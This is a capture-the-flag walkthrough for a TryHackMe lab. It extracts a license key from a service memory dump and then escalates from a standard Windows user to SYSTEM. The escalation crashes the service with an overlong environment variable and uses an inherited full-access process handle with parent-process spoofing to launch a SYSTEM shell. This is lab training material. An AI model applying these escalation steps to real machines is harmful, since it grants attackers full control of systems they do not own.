# Side Quest 4 - Hand-Me-Down

Created By: Shankar Adhikary (hacker_anna)

This guide accompanies the room [SQ4: Hand-Me-Down](https://tryhackme.com/room/sq4-hand-me-down-t18). The goal is to recover the license key left in a memory dump and obtain the Windows administrator proof. The first part requires expertise in the service process. The second exploits a privileged handle inherited by the user's tray application.

Use the TryHackMe AttackBox or a Kali machine connected to the room's VPN. Your own machine helps preserve the dumps, the helper executables, and the command history between sessions. The IP addresses and process identifiers in the examples must be replaced with those of your instance. The five helper files required are in the [scripts](scripts) folder: [sq4_modules.py](scripts/sq4_modules.py), [sq4_recover.py](scripts/sq4_recover.py), [sq4_fix_pe.py](scripts/sq4_fix_pe.py), [sq4_parent.c](scripts/sq4_parent.c), and [sq4_root.ps1](scripts/sq4_root.ps1). The dumps and recovered DLLs are generated from your Lab Machine using the commands below; the Windows executable is compiled from the included source code.

## 1. Access the machine and locate the dump

Start only the room's Lab Machine and copy the IP shown by TryHackMe. In a Kali terminal, prepare a working folder and confirm RDP access:

```bash
mkdir -p ~/sq4-hand-me-down
cd ~/sq4-hand-me-down
export TARGET='IP_DA_LAB_MACHINE'
nmap -Pn -sV -p 3389 "$TARGET"
```

Copy the five files from this guide's `scripts` folder into the working directory. If you cloned the repository on Kali, run:

```bash
cp /CAMINHO/DO/REPOSITORIO/series/advent-of-cyber/advent-of-cyber-2026-sidequest/scripts/sq4_* .
```

Connect via RDP with the `testuser` account and the password provided by the room. The `/drive` option shares the working folder with the Windows VM as `\\tsclient\sq4`:

```bash
xfreerdp3 /v:"$TARGET" /u:testuser /cert:tofu \
  /dynamic-resolution /drive:sq4,"$PWD"
```

Inside the Windows VM, open PowerShell as `testuser`. Verify the identity and the agent's diagnostic files:

```powershell
whoami
$dumpDir = 'C:\ProgramData\Timberline Systems\Device Health\crashdumps'
Get-ChildItem -LiteralPath $dumpDir |
    Sort-Object LastWriteTime -Descending |
    Select-Object Name,Length,LastWriteTime
```

At the start, the folder contains a `svchost.exe` dump generated before your access. Copy the most recent one to the redirected folder. In the test, the original name was `svchost.exe.4392.dmp`, but the process number may change:

```powershell
$initial = Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object -First 1
Copy-Item -LiteralPath $initial.FullName -Destination '\\tsclient\sq4\dump-inicial.dmp'
```

## 2. Recover the license key

Return to the Kali terminal. The dump contains UTF-16LE strings. Search for the variable that holds the license key:

```bash
file dump-inicial.dmp
strings -a -el dump-inicial.dmp | grep 'TDHA_LICENCE_KEY='
```

The value after `TDHA_LICENCE_KEY=` is the first proof. Enter only the key value, without the variable name, in the corresponding question in the room.

Answer: `[REDACTED]`

## 3. Rebuild the main module and identify the trigger

The dump also contains the service's DLL. The script `sq4_modules.py` reads the `ModuleListStream` stream of the minidump format and shows the base address and size of each module. The script `sq4_recover.py` rebuilds the module's mapped bytes from the dump's memory streams. The `sq4_fix_pe.py` adjusts the section pointers so that `rabin2` recognizes the recovered image:

```bash
python3 sq4_modules.py dump-inicial.dmp TimberlineHealthCore
read CORE_BASE CORE_SIZE _ < <(
  python3 sq4_modules.py dump-inicial.dmp TimberlineHealthCore | tail -n 1
)
python3 sq4_recover.py dump-inicial.dmp \
  "$CORE_BASE" "$CORE_SIZE" TimberlineHealthCore.memory.bin
python3 sq4_fix_pe.py \
  TimberlineHealthCore.memory.bin TimberlineHealthCore.recovered.dll
file TimberlineHealthCore.recovered.dll
```

Confirm the relevant references in the recovered module:

```bash
rabin2 -zz TimberlineHealthCore.recovered.dll |
  grep -E 'TDHA_ASSET_TAG|TDHADEBUG|TimberlineHealthExt|TimberlineHealthTray'
rabin2 -i TimberlineHealthCore.recovered.dll |
  grep -E 'CreateEnvironmentBlock|lstrcpyW|LoadLibraryW|PathAppendW'
```

The `TimberlineDHS` service loads this DLL into a `svchost.exe` running as LocalSystem. The routine reads the user's environment and copies `TDHA_ASSET_TAG` without checking the length into a 64-character UTF-16 buffer. A long entry makes the service crash and creates another dump. There is also a check for the existence of `C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log`. When this file exists, the service loads `TimberlineHealthExt.dll` from the agent's own protected folder and starts the tray application in debug mode.

To follow the instructions in a disassembler, open the module with `r2 -A TimberlineHealthCore.recovered.dll`, look up the references to `TDHA_ASSET_TAG` and `TDHADEBUG.log` with `iz` and `axt`, and examine the functions with `pdf`. Virtual addresses may change between instances because of ASLR.

## 4. Enable the extension and obtain a dump with it loaded

On the Windows VM, the `logs` directory allows `testuser` to create files. Create the file that turns on debug mode:

```powershell
$debugLog = 'C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log'
if (-not (Test-Path -LiteralPath $debugLog)) {
    New-Item -ItemType File -Path $debugLog | Out-Null
}
Get-Item -LiteralPath $debugLog | Select-Object FullName,Length
```

To confirm that the extension was loaded, generate a new dump using the vulnerable environment variable. Set 80 `A` characters in the user's environment and wait for the service's next run:

```powershell
[Environment]::SetEnvironmentVariable('TDHA_ASSET_TAG', ('A' * 80), 'User')
Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object Name,Length,LastWriteTime
```

When a dump appears with a date later than the creation of `TDHADEBUG.log`, remove the variable to stop the service's repeated crashes. Copy the new dump to Kali:

```powershell
[Environment]::SetEnvironmentVariable('TDHA_ASSET_TAG', $null, 'User')
$latest = Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object -First 1
Copy-Item -LiteralPath $latest.FullName -Destination '\\tsclient\sq4\dump-debug.dmp'
```

If the new dump does not appear after the next cycle, close and reopen the RDP session to refresh the user's environment, then check the folder again. In the test, the second capture had a different PID and was created after the log was activated.

## 5. Analyze the handle inheritance

On Kali, locate `TimberlineHealthExt.dll` in the second dump and rebuild its image:

```bash
python3 sq4_modules.py dump-debug.dmp TimberlineHealthExt
read EXT_BASE EXT_SIZE _ < <(
  python3 sq4_modules.py dump-debug.dmp TimberlineHealthExt | tail -n 1
)
python3 sq4_recover.py dump-debug.dmp \
  "$EXT_BASE" "$EXT_SIZE" TimberlineHealthExt.memory.bin
python3 sq4_fix_pe.py \
  TimberlineHealthExt.memory.bin TimberlineHealthExt.recovered.dll
rabin2 -E TimberlineHealthExt.recovered.dll
rabin2 -i TimberlineHealthExt.recovered.dll |
  grep -E 'OpenProcess|SetHandleInformation|CreateProcessAsUserW'
```

The exported function `ExtStartSession` opens **its own SYSTEM process** with `OpenProcess(PROCESS_ALL_ACCESS, TRUE, GetCurrentProcessId())`. It then marks this handle as inheritable with `SetHandleInformation(..., HANDLE_FLAG_INHERIT, HANDLE_FLAG_INHERIT)`. Finally, it calls `CreateProcessAsUserW` with the `testuser` token, the command `TimberlineHealthTray.exe /debug`, and `bInheritHandles=TRUE`.

The tray process still belongs to `testuser`, but it inherits a handle with full access to the service's `svchost.exe`. This is the privilege escalation flaw. The helper program `sq4_parent.c` enumerates the handles of the tray process, duplicates the inherited handle, and declares that SYSTEM process as the parent of a new PowerShell via `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`. The child receives the SYSTEM token; the identity must be confirmed before trusting the final proof.

## 6. Compile the helper and run the collection as SYSTEM

Compile the program on Kali with MinGW-w64:

```bash
x86_64-w64-mingw32-gcc -O2 -s \
  -o sq4_parent.exe sq4_parent.c
file sq4_parent.exe
```

The files `sq4_parent.exe` and `sq4_root.ps1` are now in the redirected folder. Copy them to a Windows user folder. The helper accepts paths with spaces:

```powershell
Copy-Item -LiteralPath '\\tsclient\sq4\sq4_parent.exe' -Destination "$env:USERPROFILE\Downloads\sq4_parent.exe"
Copy-Item -LiteralPath '\\tsclient\sq4\sq4_root.ps1' -Destination "$env:USERPROFILE\Downloads\sq4_root.ps1"
```

Identify the instance of `TimberlineHealthTray.exe` started after the debug trigger. In general, it is the most recent one:

```powershell
Get-Process -Name TimberlineHealthTray |
    Sort-Object StartTime -Descending |
    Select-Object Id,StartTime,Path
$tray = Get-Process -Name TimberlineHealthTray |
    Sort-Object StartTime -Descending |
    Select-Object -First 1
$tray.Id
```

Run the helper, pointing it to the tray application's PID and the collection script:

```powershell
& "$env:USERPROFILE\Downloads\sq4_parent.exe" $tray.Id "$env:USERPROFILE\Downloads\sq4_root.ps1"
```

The program should show a candidate handle with access to `svchost.exe` and the creation of a child process. The PIDs and the handle value vary. The script `sq4_root.ps1` writes `IDENTITY=...`, `FILE=...`, and `FLAG=...` to `C:\Users\testuser\Desktop\sq4_root_result.txt`. Read the file and check the identity and the origin of the proof:

```powershell
Get-Content -LiteralPath "$env:USERPROFILE\Desktop\sq4_root_result.txt"
```

The expected result identifies `nt authority\system` and the file `C:\Users\Administrator\Desktop\flag.txt`. Submit to the second question only the value that appears after `FLAG=`.

Answer: `[REDACTED]`

## Helper files

- [sq4_modules.py](scripts/sq4_modules.py) - lists the modules registered in a minidump.
- [sq4_recover.py](scripts/sq4_recover.py) - extracts the image of a DLL from the captured memory.
- [sq4_fix_pe.py](scripts/sq4_fix_pe.py) - adjusts the section pointers of the mapped image for static analysis.
- [sq4_parent.c](scripts/sq4_parent.c) - locates the inherited privileged handle and starts the child process with the SYSTEM parent.
- [sq4_root.ps1](scripts/sq4_root.ps1) - confirms the identity and locates the administrator proof.
